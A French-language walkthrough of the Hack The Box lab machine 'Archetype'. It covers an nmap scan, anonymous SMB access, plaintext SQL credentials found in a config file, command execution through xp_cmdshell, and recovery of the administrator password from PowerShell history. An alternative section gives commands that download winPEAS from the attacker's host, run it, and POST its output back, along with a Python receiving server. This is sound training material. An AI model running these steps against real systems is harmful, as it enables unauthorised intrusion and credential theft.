
> [!NOTE] Contexte:
>  Archetype is a very easy Windows machine that features a misconfigured Microsoft SQL server, exposed SMB shares and sensitive data exposure. An exposed SMB share can be accessed without authentication in which sensitive files can be found containing plaintext credentials. These credentials can be used to authenticate to MSSQL as the service account user through Impacket's mssqlclient tool. Command execution can then be achieved by enabling xp_cmdshell after which a reverse shell can be uploaded and triggered to get access to the host. Finally, WinPeas can be used to search for vulnerabilities which reveals a Powershell history file containing the password needed to achieve full privilege escalation.

#### ** target ip:10.129.95.187**
### Sortie Nmap

```shell
Initiating Service scan at 09:14
Scanning 12 services on 10.129.95.187
Service scan Timing: About 58.33% done; ETC: 09:16 (0:00:40 remaining)
Completed Service scan at 09:15, 56.76s elapsed (12 services on 1 host)
NSE: Script scanning 10.129.95.187.
Initiating NSE at 09:15
Completed NSE at 09:15, 12.45s elapsed
Initiating NSE at 09:15
Completed NSE at 09:15, 0.80s elapsed
Initiating NSE at 09:15
Completed NSE at 09:15, 0.00s elapsed
Nmap scan report for 10.129.95.187
Host is up (0.15s latency).
Not shown: 65496 closed tcp ports (reset)
PORT      STATE    SERVICE      VERSION
27/tcp    filtered nsw-fe
135/tcp   open     msrpc        Microsoft Windows RPC
139/tcp   open     netbios-ssn  Microsoft Windows netbios-ssn
445/tcp   open     microsoft-ds Windows Server 2019 Standard 17763 microsoft-ds
1433/tcp  open     ms-sql-s     Microsoft SQL Server 2017 14.00.1000.00; RTM
| ssl-cert: Subject: commonName=SSL_Self_Signed_Fallback
| Issuer: commonName=SSL_Self_Signed_Fallback
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-05-14T07:59:08
| Not valid after:  2056-05-14T07:59:08
| MD5:   d263a13841f71b06e49ee19bf991a24b
|_SHA-1: ef5ea4d3766de364e65f557b341b4216d9b70849
|_ssl-date: 2026-05-14T08:15:47+00:00; -2s from scanner time.
|_ms-sql-info: ERROR: Script execution failed (use -d to debug)
|_ms-sql-ntlm-info: ERROR: Script execution failed (use -d to debug)
5985/tcp  open     http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
8173/tcp  filtered unknown
8329/tcp  filtered unknown
9162/tcp  filtered apani3
16393/tcp filtered unknown
25435/tcp filtered unknown
27450/tcp filtered unknown
29307/tcp filtered unknown
31093/tcp filtered unknown
33515/tcp filtered unknown
33935/tcp filtered unknown
38428/tcp filtered unknown
40499/tcp filtered unknown
41199/tcp filtered unknown
42631/tcp filtered unknown
44825/tcp filtered unknown
45950/tcp filtered unknown

47001/tcp open     http         Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
49185/tcp filtered unknown
49664/tcp open     msrpc        Microsoft Windows RPC
49665/tcp open     msrpc        Microsoft Windows RPC
49666/tcp open     msrpc        Microsoft Windows RPC
49667/tcp open     msrpc        Microsoft Windows RPC
49668/tcp open     msrpc        Microsoft Windows RPC
49669/tcp open     msrpc        Microsoft Windows RPC
51357/tcp filtered unknown
54132/tcp filtered unknown
56810/tcp filtered unknown
56853/tcp filtered unknown
58013/tcp filtered unknown
60713/tcp filtered unknown
63333/tcp filtered unknown
64444/tcp filtered unknown
64560/tcp filtered unknown

Service Info: OSs: Windows, Windows Server 2008 R2 - 2012; CPE: cpe:/o:microsoft:windows

Host script results:
| smb-os-discovery: 
|   OS: Windows Server 2019 Standard 17763 (Windows Server 2019 Standard 6.3)
|   Computer name: Archetype
|   NetBIOS computer name: ARCHETYPE\x00
|   Workgroup: WORKGROUP\x00
|_  System time: 2026-05-14T01:15:39-07:00
|_clock-skew: mean: 1h44m58s, deviation: 3h30m02s, median: -2s
| smb2-time: 
|   date: 2026-05-14T08:15:38
|_  start_date: N/A
| smb-security-mode: 
|   account_used: guest
|   authentication_level: user
|   challenge_response: supported
|_  message_signing: disabled (dangerous, but default)
| smb2-security-mode: 
|   311: 
|_    Message signing enabled but not required

NSE: Script Post-scanning.
Initiating NSE at 09:15
Completed NSE at 09:15, 0.00s elapsed
Initiating NSE at 09:15
Completed NSE at 09:15, 0.00s elapsed
Initiating NSE at 09:15
Completed NSE at 09:15, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 216.51 seconds
           Raw packets sent: 145176 (6.388MB) | Rcvd: 104240 (4.170MB)

```


### 445

```bash
[May 14, 2026 - 09:20:04 (WAT)] exegol-htb_Dlab Archetype # netexec smb $target -u 'guest' -p '' --shares
SMB         10.129.95.187   445    ARCHETYPE        [*] Windows Server 2019 Standard 17763 x64 (name:ARCHETYPE) (domain:Archetype) (signing:False) (SMBv1:True) (Null Auth:True)
SMB         10.129.95.187   445    ARCHETYPE        [+] Archetype\guest: 
SMB         10.129.95.187   445    ARCHETYPE        [*] Enumerated shares
SMB         10.129.95.187   445    ARCHETYPE        Share           Permissions     Remark
SMB         10.129.95.187   445    ARCHETYPE        -----           -----------     ------
SMB         10.129.95.187   445    ARCHETYPE        ADMIN$                          Remote Admin
SMB         10.129.95.187   445    ARCHETYPE        backups         READ            
SMB         10.129.95.187   445    ARCHETYPE        C$                              Default share
SMB         10.129.95.187   445    ARCHETYPE        IPC$            READ            Remote IPC
```

On va s’interresser au partage partage backup 

```bash
smbclient //$target/backups -U 'guest' -p ''
```

On tombe sur un fichier comportant un mot de passe

```xml
<DTSConfiguration>
     <DTSConfigurationHeading>
         <DTSConfigurationFileInfo GeneratedBy="..." GeneratedFromPackageName="..." GeneratedFromPackageID="..." GeneratedDate="20.1.2019 10:  01:34"/>
     </DTSConfigurationHeading>
     <Configuration ConfiguredType="Property" Path="\Package.Connections[Destination].Properties[ConnectionString]" ValueType="String">
         <ConfiguredValue>Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\sql_svc;Initial Catalog=Catalog;Provider=SQLNCLI10.1;Persist    Security Info=True;Auto Translate=False;</ConfiguredValue>
     </Configuration>
 </DTSConfiguration>
```

user:ARCHETYPE\sql_svc

password:M3g4c0rp123

Ces identifiants vont nous permettre de nous connecter au  serveur microsoft sql avec la commande suivante

```bash
mssqlclient.py ARCHETYPE/sql_svc:M3g4c0rp123@$target -windows-auth
```

![](images/image-64.png)

une fois connecté, pour exécuter les commandes, il faut dans un pemier temps activer la command Execution avec **enable_xp_cmdshell**

![](images/image-65.png)

On voit bien qu’on est connecté. Maintenant retrouvons le flag user.txt et faire une élevation de privilège pour trouver le flag root.txt

![](images/image-66.png)

Tout d’abord vérifions  l'historique PowerShell , Il contient souvent directement le mot de passe admin :

```php
xp_cmdshell type C:\Users\sql_svc\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

![](images/image-67.png)

Et bingo on tombe sur les identifiant de l’admin

administrator:MEGACORP_4dm1n!!

On tente une connexion evil-winrm

![](images/image-68.png)

Et voilà

### Autre méthode

uploader winpeas sur la cible

Ce payload va nous permettre de voir les vecteurs d’attaques sur la cible, les binaires, les privilèges, etc… qu’on peut exploiter. Dans notre cas, l’exécution de ce payload vas nous permettre d’indiquer le fichier ConsoleHost_history.txt comportant le mot de passe de l’administrateur. 

```php
# 1- ouvertur de serveur sur la machine attaquante 
python3 -m http.server 80
#télécharger le fichier sur la cibe 
powershell -c "Invoke-WebRequest http://10.10.15.185/winPEASx64.exe -OutFile C:\Windows\Temp\winPEAS.exe"
#Exécuter le payload sur la cibe et stocker la sortie dans un fichier
xp_cmdshell C:\Windows\Temp\winPEAS.exe > C:\Users\sql_svc\Desktop\winout.txt 2>&1
#Récupérer la sortie vers l'attaquant 
xp_cmdshell powershell -c "Invoke-WebRequest -Uri http://10.10.15.185/upload -Method POST -InFile C:\Users\sql_svc\Desktop\winout.txt"
```

- Script python pour le transfert du fichier

```python
python3 -c "
import http.server, os

class Handler(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers['Content-Length'])
        data = self.rfile.read(length)
        with open('winpeas_output.txt', 'wb') as f:
            f.write(data)
        self.send_response(200)
        self.end_headers()

http.server.HTTPServer(('0.0.0.0', 80), Handler).serve_forever()
"
```

En résumé, l’objectif de cette machine est de trouver les premiers identifiants pour se connecter au serveur ( ce qui figure dans le partage SMB), une fois connecté au serveur, la lecture du fichier ConsoleHost_history.txt nous a permis d’avoir les mots de passe de l’adminstrateur ce qui nous a permis de prendre le contrôle total de la machine. 
